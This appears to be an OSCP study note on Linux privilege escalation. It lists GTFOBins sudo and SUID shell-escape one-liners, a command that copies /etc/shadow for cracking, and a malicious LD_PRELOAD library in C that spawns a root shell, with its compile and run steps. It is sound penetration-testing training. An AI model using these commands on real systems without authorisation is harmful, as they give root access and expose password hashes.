---
tags: [oscp, privesc, linux, sudo, suid, gtfobins]
aliases: [sudo -l, SUID, GTFOBins, LD_PRELOAD]
---

# :LiLockOpen: Sudo and SUID/SGID

Back to [[00 - Linux PrivEsc MOC]]

The two most common Linux root paths. Both lean on **[GTFOBins](https://gtfobins.github.io)** — bookmark it.

## :LiCompass: sudo -l

```bash
sudo -l
```
Interpret the output:
- `(ALL : ALL) ALL` → you can do anything: `sudo su` / `sudo /bin/bash`.
- `(root) NOPASSWD: /usr/bin/<binary>` → run that binary as root with no password → **GTFOBins it**.
- `(root) /usr/bin/<binary>` → same but needs your password.

### GTFOBins sudo pattern
Search the binary on GTFOBins → "Sudo" section → paste the one-liner. Examples:
```bash
:: find
sudo find . -exec /bin/sh \; -quit

:: vim
sudo vim -c ':!/bin/sh'

:: awk
sudo awk 'BEGIN {system("/bin/sh")}'

:: old nmap → !sh
sudo nmap --interactive

:: then !/bin/sh
sudo less /etc/profile

:: env
sudo env /bin/sh

sudo python3 -c 'import os; os.system("/bin/sh")'

sudo perl -e 'exec "/bin/sh";'
```

### Abusing sudo even without an obvious shell binary
```bash
:: If you can run a binary that reads/writes files as root:
:: then crack → [[00 - Password Attacks MOC|Password Attacks]]
sudo cp /etc/shadow /tmp/shadow

:: Overwrite /etc/passwd or add an SSH key as root
```

### sudo environment tricks
- `LD_PRELOAD` / `LD_LIBRARY_PATH` set in `env_keep` → inject a malicious library (below).
- `sudoedit` / specific CVEs (e.g., **Baron Samedit CVE-2021-3156**) if sudo version is old: `sudo --version`.

## :LiTarget: SUID / SGID binaries

A **SUID** binary runs with the **owner's** privileges (often root), regardless of who runs it.

### Find them
```bash
find / -perm -4000 -type f 2>/dev/null

find / -perm -u=s -type f 2>/dev/null

:: s in owner exec bit: -rwsr-xr-x
ls -la /path/to/binary
```

### Baseline vs interesting
> [!note] Normal SUID (ignore): `passwd`, `sudo`, `su`, `mount`, `ping`, `chsh`, `pkexec` (unless CVE), `gpasswd`. **Interesting**: `find`, `nmap`, `vim`, `nano`, `cp`, `python`, `bash`, `less`, `more`, `awk`, `env`, custom company binaries.

### GTFOBins SUID pattern
Search the binary → "SUID" section. Examples:
```bash
:: find
./find . -exec /bin/sh -p \; -quit

:: bash (preserve privileges with -p)
./bash -p

:: cp — overwrite /etc/passwd
:: vim
./vim -c ':!/bin/sh -p'

:: nmap (old)
:: then !sh
./nmap --interactive
```
> [!tip] `-p` matters: `bash`/`sh` drop privileges by default; `-p` preserves the SUID euid so you stay root.

### Custom SUID binary (no GTFOBins entry)
```bash
:: Inspect what it does
strings /path/suidbin

ltrace /path/suidbin

:: Common flaw: it calls another binary WITHOUT a full path → PATH hijack
:: e.g., it runs `service` or `cat` → put a malicious one earlier in PATH
```
PATH hijack technique → [[04 - Cron PATH and Writable Files]].

## :LiDna: LD_PRELOAD / shared library injection

If `sudo -l` shows `env_keep += LD_PRELOAD` (or `LD_LIBRARY_PATH`):
```c
// evil.c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0); setuid(0);
    system("/bin/bash -p");
}
```
```bash
gcc -fPIC -shared -o /tmp/evil.so evil.c -nostartfiles

sudo LD_PRELOAD=/tmp/evil.so <allowed_binary>
```

## Shared object hijack (SUID calling a writable .so)
```bash
:: Find libraries a SUID binary loads from a writable path
ldd /path/suidbin

:: If it loads a .so you can write, compile a malicious one with the same name
```

> [!warning] Note your changes
> Overwriting `/etc/passwd`, `/etc/shadow`, or binaries can lock you out or break the box. Keep backups and log changes for the report.

Next → [[04 - Cron PATH and Writable Files]] and [[05 - Linux Credentials and Capabilities]].

## :LiTriangleAlert: Common errors & fixes

> [!bug] `sudo: a password is required` and you don't have it
> The entry isn't `NOPASSWD`. You need the user's password — hunt for it ([[05 - Linux Credentials and Capabilities]]) or find another vector. GTFOBins sudo tricks still need you to pass the `sudo` auth first.

> [!bug] GTFOBins payload runs but you're still your own user
> For SUID binaries, the shell **dropped privileges**. Use `-p`: `./bash -p`, `./find . -exec /bin/sh -p \; -quit`. `sh`/`bash` reset euid unless told to preserve it.

> [!bug] `sudo <binary>` opens the program but no shell escape works
> Check the GTFOBins page for that **exact** binary — the escape differs (`!sh`, `:!sh`, `-c`, `--exec`). Some need a specific flag. If none exist, the binary may only allow file read/write — use that to read `/etc/shadow` or write to `/etc/passwd`.

> [!bug] `LD_PRELOAD` ignored
> It only works if `sudo -l` shows `env_keep += LD_PRELOAD` (or `LD_LIBRARY_PATH`). Without it, the dynamic loader strips the var for SUID/sudo. Try `LD_LIBRARY_PATH` if that's the one kept, or a different vector.

> [!bug] Compiled `.so` but `cannot open shared object file`
> Path/permission wrong, or compiled for wrong arch. Recompile: `gcc -fPIC -shared -o /tmp/evil.so evil.c -nostartfiles`, use an absolute path, ensure it's world-readable.

> [!bug] Custom SUID binary — no GTFOBins entry
> `strings`/`ltrace` it. If it calls another binary **without a full path**, do a **PATH hijack** ([[04 - Cron PATH and Writable Files]]). If it reads a file you control, abuse that.

> [!bug] `sudo` version looks old — is it exploitable?
> `sudo --version`. `< 1.9.5p2` → **Baron Samedit (CVE-2021-3156)**; `1.8.2–1.8.31`/`1.9.0–1.9.5p1` heap overflow. See [[06 - Kernel NFS Docker and Misc]].
